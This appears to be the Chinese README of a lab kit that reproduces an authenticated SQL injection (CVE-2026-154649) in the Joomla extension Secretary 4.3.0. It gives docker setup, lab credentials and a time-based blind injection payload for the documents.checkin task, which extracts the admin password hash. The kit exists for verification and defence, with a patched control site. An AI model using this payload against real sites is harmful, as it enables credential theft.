# Secretary 4.3.0 漏洞复现交付（CVE-2026-154649）

本目录是 **CVE-2026-154649**（Joomla 扩展 Secretary 3.1.4–4.3.0 的列表控制器 `checkin` 任务
SQL 注入，CVSS 4.0 7.7 HIGH / CWE-89）的可复现环境 + 证据。结论写在 `REPORT-CVE-2026-154649.md`，
本文件只做导航。

## 目录

| 路径 | 说明 |
|---|---|
| `secretary_4.3.0.tar` | 镜像 tar（约 1.04 GB，`docker load -i` 导入） |
| `MANIFEST.json` | 交付契约（镜像 digest、tar sha256/字节数、CVE 结论、nonce、pcap） |
| `REPORT-CVE-2026-154649.md` | 复现报告（结论 **PASS**，含判定依据、对照、边界） |
| `poc/cve-2026-154649.py` | 可独立运行的 PoC（末行 `REPRO_VERDICT: ...`） |
| `evidence/CVE-2026-154649.pcap` | 1736 帧抓包（含本次 nonce 与 137 条注入请求） |
| `evidence/SHA256SUMS`、`evidence/MAP.tsv` | 证据校验和 / 抓包溯源 |
| `docs/CVE-2026-154649-nvd-candidates.md` | 自动扩展检索（NVD/CVE.org）的候选记录（0 个候选） |

## 镜像

- 导入（tar 校验和以 `MANIFEST.json` 的 `tar_sha256` / `tar_bytes` 为准，没有伴生 `.tar.sha256`）：
  ```bash
  sha256sum *.tar          # 应为 b95836718f55fdf3bb37299172e9ff45cd5890a5b34777939e76fcd48376d8e5
  stat -c%s *.tar          # 应为 1037466112
  docker load -i *.tar
  docker images            # 查导入后的镜像名：secretary:4.3.0
  ```
  镜像 tag 为 `secretary:4.3.0`（构建时也按内部约定打了 `<prefix>/secretary:4.3.0` 的本地 tag，
  两者 digest 相同；`<prefix>` 见 `config.json` 的 `image_prefix`）。镜像 digest：
  `sha256:2554079b84223a55e640f3a9829ae85c8c2fd2b8c657a342198f403beb717b0b`。
- 内容：debian:bookworm-slim + apache2 2.4.72 + PHP 8.2（mod_php）+ MariaDB 10.11，
  Joomla 5.4.12 官方完整包，Secretary 4.3.0（上游 tag `4.3.0` 的 `com_secretary/` 包，**未改动**）
  与 Secretary 4.4.0（上游 tag `4.4.0`，修复版对照）。数据库随镜像落盘，无需外部 DB。
- 两个站点（同一镜像、两个 Apache 监听）：
  | 容器端口 | DocumentRoot | Secretary | 用途 |
  |---|---|---|---|
  | 80 | `/var/www/html` | **4.3.0** | 受害目标（`documents` 列表 3 条记录） |
  | 8080 | `/var/www/html-fixed` | **4.4.0** | 修复版对照（同一注入请求不触发） |
- 启动（建议只绑 127.0.0.1；端口可自选）：
  ```bash
  docker run -d --name secretary-lab -p 127.0.0.1:18190:80 -p 127.0.0.1:18191:8080 secretary:4.3.0
  docker port secretary-lab        # 若用 -P，端口每次重新分配，必须用 docker port 现查
  ```
  启动后约 5–10 秒才可用（entrypoint 先起 MariaDB 并等就绪，再起 Apache）。容器内不申请任何特权，
  不需要 `--privileged` / `--network host` / 额外 `--cap-add`。
- 默认凭据（实验用，**弱口令**，请勿原样用于任何对外环境）：
  - 前台低权限用户：`viewer` / `ViewerPass#2026`（Joomla `Registered` 组，仅授予
    `com_secretary.document` 的 `core.show`）；PoC 用它
  - Joomla 超级管理员：`admin` / `JoomlaAdmin#2026`（后台 `/administrator/`）
  - 数据库：库 `joomla`（对照站 `joomla_fixed`），用户 `joomla` / `JoomlaLab2026`（仅 127.0.0.1）
  - 站点名：`Secretary Lab`（对照站 `Secretary Lab (patched 4.4.0)`）

## 一键验证

```bash
# 1) 服务可用
docker run -d --name secretary-lab -p 127.0.0.1:18190:80 -p 127.0.0.1:18191:8080 secretary:4.3.0
sleep 8
curl -s --noproxy '*' -o /dev/null -w '%{http_code}\n' http://127.0.0.1:18190/index.php   # 200
curl -s --noproxy '*' -o /dev/null -w '%{http_code}\n' http://127.0.0.1:18191/index.php   # 200

# 2) 直接跑 PoC（默认 target=127.0.0.1:18190 / control=127.0.0.1:18191）
REPRO_NONCE=demo python3 poc/cve-2026-154649.py
#   -> 时间盲注 delta≈1.8s，读出 admin 密码哈希前缀 $2y$10$3HBWu 与标记 8f19a7c2；
#      4.4.0 对照不延时；末行 REPRO_VERDICT: PASS ...

# 3) 带抓包与 nonce 绑定的严格复现（本目录证据即由此产生）
bash "$KIT/scripts/repro-verify.sh" poc/cve-2026-154649.py --cve CVE-2026-154649 \
    --target http://127.0.0.1:18190 \
    --capture-filter "tcp port 18190 or tcp port 18191" --iface lo \
    --timeout 240 --force --project . --update-manifest
#   末行应为 REPRO_VERIFY: PASS
```

PoC 说明：
- 先以低权限前台账号 `viewer` 登录 `index.php/component/users/login`，再从 profile 页取 CSRF token。
- 向 `index.php?option=com_secretary&task=documents.checkin` POST
  `cid[0]=0) OR (SELECT IF((<cond>), SLEEP(x), 0)) OR id IN (0`。
- 敏感数据：`j_users.password`（admin 的 bcrypt 哈希）前缀 `$2y$10$3HBWu`；种子标记
  `j_secretary_subjects.lastname` = `8f19a7c2`。完整哈希见报告 §5.2 或
  `docker exec secretary-lab mysql -uroot joomla -N -e "select password from j_users where username='admin'"`。

## 已知现象（不是坏了）

- 容器启动需要 5–10 秒（MariaDB 先起）。
- Joomla 默认开启 SEF：`index.php?option=...` 的 GET 会 301 到 `/index.php/component/...`，
  PoC 对 GET 跟随跳转；`checkin` 的 POST 直接发 `index.php?...&task=documents.checkin` 不跳转。
- `SLEEP()` 的延时是 `SLEEP 值 × 表行数`（documents 表 3 行，非相关子查询按行求值 3 次），
  PoC 会先标定倍率再按 `SLEEP/倍率` 做逐位二分（默认 0.6s / 3 = 0.2s，总延时约 0.6s）。
- 未登录直接 POST `documents.checkin` 返回 200 的无权限提示（`alert-danger`），不会注入。
- 语法错误的 `cid[]` payload 会让页面返回 500 并显示 `Error: 1064`；最终 PoC payload 括号配平。
- 站点首页是默认 Joomla 首页（`<title>Home</title>`），前台不展示 Secretary 菜单
  （组件通过直接 URL 访问；`core.show` 授权已给 Registered 组）。
- 两个站点共用同一个 MariaDB 实例（库 `joomla` / `joomla_fixed`）。

## 安全声明

- 镜像里的口令（`viewer` / `ViewerPass#2026`、`admin` / `JoomlaAdmin#2026`、DB `JoomlaLab2026`）
  是**实验弱口令**，没有任何加固。
- 这是一个**故意存在已认证 SQL 注入**的靶场镜像：**严禁**把 80 / 8080 端口暴露到公网或不可信网络；
  建议按上面的命令只绑定 `127.0.0.1`，用完 `docker rm -f secretary-lab`。
- 默认不要用 `docker run -P`（它会发布到宿主所有接口）。

## 边界：这个环境不展示什么

- 只证明了 Secretary **4.3.0** 在 Joomla 5.4.12 + PHP 8.2 + MariaDB 上、前台低权限用户
  （`Registered` 组 + `core.show`）通过 `documents.checkin` 可 SQL 注入；4.4.0 同请求被过滤。
- 没有验证 `subjects` / `folders` / `products` 的 `checkin`（同源代码继承）、后台入口、
  PostgreSQL 后端、Joomla 4.x/6.x。
- 详见 `REPORT-CVE-2026-154649.md` 的 §2（前置条件）与 §7（没测/边界）。

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-154649 | PASS | 1736 | evidence/CVE-2026-154649.pcap | poc/cve-2026-154649.py | REPORT-CVE-2026-154649.md | low-priv frontend user 'viewer' POSTed cid[0]=<SQL> to task=documents.checkin on Secretary 4.3.0: SLEEP oracle delta=1.79s (x3), blind-extracted admin bcrypt hash prefix '$2y$10$3HBWu' and Secretary marker '8f19a7c2'; patched 4.4.0 did not delay (0.019s) |

总计 1 条：PASS=1 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->
